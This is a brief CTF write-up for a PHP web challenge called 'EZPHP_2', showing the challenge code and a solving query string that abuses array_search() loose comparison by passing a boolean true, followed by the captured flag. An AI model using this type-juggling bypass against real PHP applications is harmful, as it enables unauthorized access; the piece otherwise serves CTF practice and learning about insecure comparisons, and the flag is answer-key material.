---
title: "EZPHP_2"
tags:
  - ctf
  - 青岑CTF
  - web部分
---

# EZPHP_2

77```php
<?php
show_source(__FILE__);
include("flag.php");
if (!isset($_GET['qc']) || $_GET['qc'] === '') exit("no");
$qc = (array)json_decode($_GET['qc'], true);
if (!isset($qc["n"]) || !is_array($qc["n"]) || empty($qc["n"])) die("no");
if (array_search("QCCTF", $qc) === false) die("no...");
if (array_search("QCyyds", $qc["n"]) === false) die("no...");
foreach ($qc["n"] as $val) {
    if ($val === "QCyyds") die("no......");
}
echo $flag;  no
```text

精简一下：

```php
$qc = (array)json_decode($_GET['qc'], true);
if (!isset($qc["n"]) || !is_array($qc["n"]) || empty($qc["n"])) die("no");
if (array_search("QCCTF", $qc) === false) die("no...");
if (array_search("QCyyds", $qc["n"]) === false) die("no...");
foreach ($qc["n"] as $val) {
    if ($val === "QCyyds") die("no......");
}
echo $flag;
```text

?qc={"n":\[true],"1":"QCCTF"}

同样用到了array_search()的**弱比较特性**

flag:

```
flag{2a7fe1f4-b2b1-4181-9af8-606ffacd42a9}
```text


```
